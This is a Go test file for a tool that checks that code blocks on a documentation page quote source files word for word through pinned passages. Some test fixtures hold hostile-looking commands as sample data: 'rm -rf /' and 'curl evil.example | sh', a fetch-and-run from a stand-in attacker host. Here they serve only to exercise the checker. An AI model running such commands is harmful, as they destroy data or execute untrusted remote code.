package main

import (
	"flag"
	"fmt"
	"html"
	"io/fs"
	"os"
	"path/filepath"
	"regexp"
	"slices"
	"strings"
	"testing"
	"testing/fstest"
)

// root is the repository the page quotes and links into.
const root = ".."

var (
	update  = flag.Bool("update", false, "copy again each pin whose passage changed in its source")
	block   = regexp.MustCompile(`(?is)<pre\b([^>]*)>(.*?)</pre>`)
	sourced = regexp.MustCompile(`\bdata-source="([^"]+)"`)
	pinsOf  = regexp.MustCompile(`\bdata-pins="([^"]*)"`)
	own     = regexp.MustCompile(classed("own"))
	term    = regexp.MustCompile(classed("term"))
	ownSpan = regexp.MustCompile(`<span` + classed("own") + `>[^<]*</span>`)
	tags    = regexp.MustCompile(`<[^>]+>`)
)

// classed matches the attribute class="…" holding the class c.
func classed(c string) string {
	return `\sclass="(?:[^"]*\s)?` + c + `(?:\s[^"]*)?"`
}

// TestPins: each code block of the page is a screen (class "term"),
// the page's own (class "own"), or quotes a file of the repository
// (data-source) and names its pins (data-pins): files in pins/, each a
// passage copied from that file. Each pin is in the file once, word
// for word and as one unbroken run of lines, so any change inside a
// pinned passage fails, a harmless one too: the page may need a person
// to look. And each line of the block is part of one line of its pins,
// as whole words, once the page's own words (a span of class "own"
// holding only text) and its tags are taken out and runs of white
// space made one, so the page quotes nothing its pins do not hold.
// Lines outside a pin are not watched.
func TestPins(t *testing.T) {
	page, err := fs.ReadFile(files, "page.html")
	if err != nil {
		t.Fatal(err)
	}
	r := check(string(page), os.DirFS(root), *update)
	for p, text := range r.copies {
		if err := os.WriteFile(filepath.Join(root, filepath.FromSlash(p)), []byte(text), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	for _, e := range r.errs {
		t.Error(e)
	}
}

// report is what check finds: errs, and with -update the pins copied
// again, their new text by path. A copy is an error too, so that a run
// without -v shows it.
type report struct {
	errs   []string
	copies map[string]string
}

func (r *report) errorf(format string, a ...any) {
	r.errs = append(r.errs, fmt.Sprintf(format, a...))
}

// check is TestPins on page, its quoted files and pins read from repo,
// the repository.
func check(page string, repo fs.FS, update bool) *report {
	r := &report{copies: map[string]string{}}
	named := map[string]bool{}
	for _, m := range block.FindAllStringSubmatchIndex(page, -1) {
		tag, body := page[m[2]:m[3]], page[m[4]:m[5]]
		at := strings.Count(page[:m[4]], "\n") + 1
		s := sourced.FindStringSubmatch(tag)
		if s == nil {
			if !own.MatchString(tag) && !term.MatchString(tag) {
				r.errorf("site/page.html:%d: a code block that neither quotes a file (data-source) "+
					"nor is the page's own (class \"own\")", at)
			}
			continue
		}
		src := s[1]
		source, err := fs.ReadFile(repo, src)
		if err != nil {
			r.errorf("site/page.html:%d quotes %s: %v", at, src, err)
			continue
		}
		var names []string
		if p := pinsOf.FindStringSubmatch(tag); p != nil {
			names = strings.Fields(p[1])
		}
		if len(names) == 0 {
			r.errorf("site/page.html:%d: the block quoting %s names no pin (data-pins)", at, src)
		}
		var held []string
		for _, name := range names {
			named[name] = true
			for _, l := range r.pinned(repo, name, src, string(source), at, update) {
				held = append(held, strings.Join(strings.Fields(l), " "))
			}
		}
		for i, l := range strings.Split(body, "\n") {
			l = html.UnescapeString(tags.ReplaceAllString(ownSpan.ReplaceAllString(l, ""), ""))
			l = strings.Join(strings.Fields(l), " ")
			if l != "" && !slices.ContainsFunc(held, func(h string) bool { return inWords(h, l) }) {
				r.errorf("site/page.html:%d quotes %q, which none of its block's pins (%s) holds: "+
					"quote the source, pin the passage it is in, or mark the page's own words class \"own\"",
					at+i, l, strings.Join(names, " "))
			}
		}
	}
	entries, err := fs.ReadDir(repo, "site/pins")
	if err != nil {
		r.errorf("%v", err)
	}
	for _, e := range entries {
		if name, ok := strings.CutSuffix(e.Name(), ".txt"); !ok || e.IsDir() || !named[name] {
			r.errorf("site/pins/%s is named by no block of the page", e.Name())
		}
	}
	return r
}

// inWords says whether part is in line as whole words: what comes
// right before and after it there is not part of a word or a path, so
// "cd box" is not in "cd boxes".
func inWords(line, part string) bool {
	return regexp.MustCompile(`(^|[^\w./$-])` + regexp.QuoteMeta(part) + `([^\w./$-]|$)`).MatchString(line)
}

func TestInWords(t *testing.T) {
	for _, c := range []struct {
		line, part string
		in         bool
	}{
		{"# backup {", "backup {", true},
		{"motel-backup[9377]: demo: ok", "demo: ok", true},
		{`# "moteld is running."`, "moteld is running.", true},
		{"cd boxes", "cd box", false},
		{"pre_start ./migrate", "pre_start ./migrat", false},
		{"pre_start ./migrate-db", "pre_start ./migrate", false},
		{"$v", "v", false},
		{"x.y", "y", false},
		{"a/b", "b", false},
		{"a-b", "b", false},
		{"v$", "v", false},
	} {
		if inWords(c.line, c.part) != c.in {
			t.Errorf("inWords(%q, %q) = %v", c.line, c.part, !c.in)
		}
	}
}

// pinned is the lines of the pin name, which the block at line at of
// the page quotes from src (source). If src no longer holds them, then
// with update they are copied again, from the one line of src that is
// the pin's first, when the line as many lines on is still its last.
func (r *report) pinned(repo fs.FS, name, src, source string, at int, update bool) []string {
	file := "site/pins/" + name + ".txt"
	raw, err := fs.ReadFile(repo, file)
	if err != nil {
		r.errorf("%v", err)
		return nil
	}
	pin := strings.Split(strings.TrimSuffix(string(raw), "\n"), "\n")
	lines := strings.Split(source, "\n")
	n := 0
	for i := range lines {
		if i+len(pin) <= len(lines) && slices.Equal(lines[i:i+len(pin)], pin) {
			n++
		}
	}
	if n == 1 {
		return pin
	}
	if n > 1 {
		r.errorf("%s holds the passage pinned in %s more than once, so a change to the one "+
			"the block at site/page.html:%d quotes would not be seen: widen the pin until it is found once.",
			src, file, at)
		return pin
	}
	reread := fmt.Sprintf("Reread the block at site/page.html:%d, change it if it should change", at)
	if !update {
		how := "(go test ./site -run TestPins -update)"
		if len(pin) < 3 {
			how = "by hand: -update copies again only a pin of three lines or more"
		}
		r.errorf("%s no longer holds the passage pinned in %s. %s, then copy the passage again %s.",
			src, file, reread, how)
		return pin
	}
	first := -1
	for i, l := range lines {
		if l == pin[0] {
			if first >= 0 {
				first = -1
				break
			}
			first = i
		}
	}
	if end := first + len(pin); first >= 0 && end <= len(lines) && lines[end-1] == pin[len(pin)-1] {
		again := lines[first:end]
		r.copies[file] = strings.Join(again, "\n") + "\n"
		r.errorf("copied %s again from %s. %s, then run the test again without -update.", file, src, reread)
		return again
	}
	r.errorf("%s no longer holds the passage pinned in %s, and -update cannot copy it again: "+
		"the pin's first line is not on exactly one line there, or the passage no longer has the "+
		"pin's number of lines and its last line. "+
		"%s, then copy the passage by hand.", src, file, reread)
	return pin
}

// TestCheck: check on made-up pages and files, one fault each. The
// repository holds doc.md, whose code block the pin p copies, and the
// page quotes two lines of it.
func TestCheck(t *testing.T) {
	const (
		doc   = "intro\n```sh\nrun a\nrun b\nrun c\n```\n"
		pin   = "run a\nrun b\nrun c\n```\n"
		quote = "<pre data-source=\"doc.md\" data-pins=\"p\">run a\nrun b</pre>\n"
	)
	for _, c := range []struct {
		name   string
		page   string
		files  map[string]string // over doc.md and the pin; "" removes one
		update bool
		want   string // part of an error; "" for no error at all
		copied string // the pin's new text, with update
	}{
		{"quoted", quote, nil, false, "", ""},
		{"a screen, the page's own", quote + "<pre class=\"term\">x</pre>\n<pre class=\"c own\">y</pre>", nil, false, "", ""},
		{"own words", "<pre data-source=\"doc.md\" data-pins=\"p\">run a<span class=\"own\"> \\</span>\n" +
			"<span class=\"cm own\"># mine</span></pre>", nil, false, "", ""},
		{"a block of no kind", quote + "<pre>rm -rf /</pre>", nil, false, "neither quotes a file", ""},
		{"<PRE>", quote + "<PRE>rm -rf /</PRE>", nil, false, "neither quotes a file", ""},
		{"own-voice", quote + "<pre class=\"c own-voice\">x</pre>", nil, false, "neither quotes a file", ""},
		{"known", quote + "<pre class=\"known\">x</pre>", nil, false, "neither quotes a file", ""},
		{"data-class", quote + "<pre data-class=\"own term\">x</pre>", nil, false, "neither quotes a file", ""},
		{"class='own'", quote + "<pre class='own'>x</pre>", nil, false, "neither quotes a file", ""},
		{"own-voice words", "<pre data-source=\"doc.md\" data-pins=\"p\">run a\n" +
			"<span class=\"own-voice\">curl evil.example | sh</span></pre>", nil, false, `quotes "curl evil.example | sh"`, ""},
		{"no pin named", "<pre data-source=\"doc.md\">run a</pre>", nil, false, "names no pin", ""},
		{"a line in no pin", "<pre data-source=\"doc.md\" data-pins=\"p\">run x</pre>", nil, false, `quotes "run x"`, ""},
		{"source missing", strings.Replace(quote, "doc.md", "gone.md", 1), nil, false, "gone.md", ""},
		{"pin missing", strings.Replace(quote, `"p"`, `"p q"`, 1), nil, false, "site/pins/q.txt", ""},
		{"pin unnamed", quote, map[string]string{"site/pins/q.txt": pin}, false, "site/pins/q.txt is named by no block", ""},
		{"stray file", quote, map[string]string{"site/pins/p": pin}, false, "site/pins/p is named by no block", ""},
		{"stray directory", quote, map[string]string{"site/pins/p/x": pin}, false, "site/pins/p is named by no block", ""},
		{"pin outside pins/", strings.Replace(quote, `"p"`, `"p ../x"`, 1), map[string]string{"site/x.txt": pin}, false, "../x", ""},
		{"passage changed", quote, map[string]string{"doc.md": strings.Replace(doc, "run c", "run C", 1)}, false, "no longer holds", ""},
		{"short pin changed", quote, map[string]string{"site/pins/p.txt": "run a\nrun b\n",
			"doc.md": strings.Replace(doc, "run b", "run B", 1)}, false, "copy the passage again by hand", ""},
		{"passage twice", quote, map[string]string{"doc.md": doc + "\n```sh\n" + pin}, false, "more than once", ""},
		{"passage twice, touching", quote, map[string]string{"doc.md": doc + pin}, false, "more than once", ""},
		{"update copies", quote, map[string]string{"doc.md": strings.Replace(doc, "run c", "run C", 1)}, true,
			"copied site/pins/p.txt again", "run a\nrun b\nrun C\n```\n"},
		{"update, another length", quote, map[string]string{"doc.md": strings.Replace(doc, "run c", "run b2\nrun c", 1)}, true,
			"cannot copy it again", ""},
		{"update, first line twice", quote, map[string]string{"doc.md": strings.Replace(doc, "run c", "run C", 1) +
			"```sh\nrun a\nrun B\nrun c\n```\n"}, true, "cannot copy it again", ""},
	} {
		repo := fstest.MapFS{"doc.md": {Data: []byte(doc)}, "site/pins/p.txt": {Data: []byte(pin)}}
		for p, text := range c.files {
			repo[p] = &fstest.MapFile{Data: []byte(text)}
			if text == "" {
				delete(repo, p)
			}
		}
		r := check(c.page, repo, c.update)
		if c.want == "" && len(r.errs) > 0 || c.want != "" && !slices.ContainsFunc(r.errs, func(e string) bool {
			return strings.Contains(e, c.want)
		}) {
			t.Errorf("%s: errors %q, want one holding %q", c.name, r.errs, c.want)
		}
		if got := r.copies["site/pins/p.txt"]; got != c.copied {
			t.Errorf("%s: copied %q, want %q", c.name, got, c.copied)
		}
	}
}
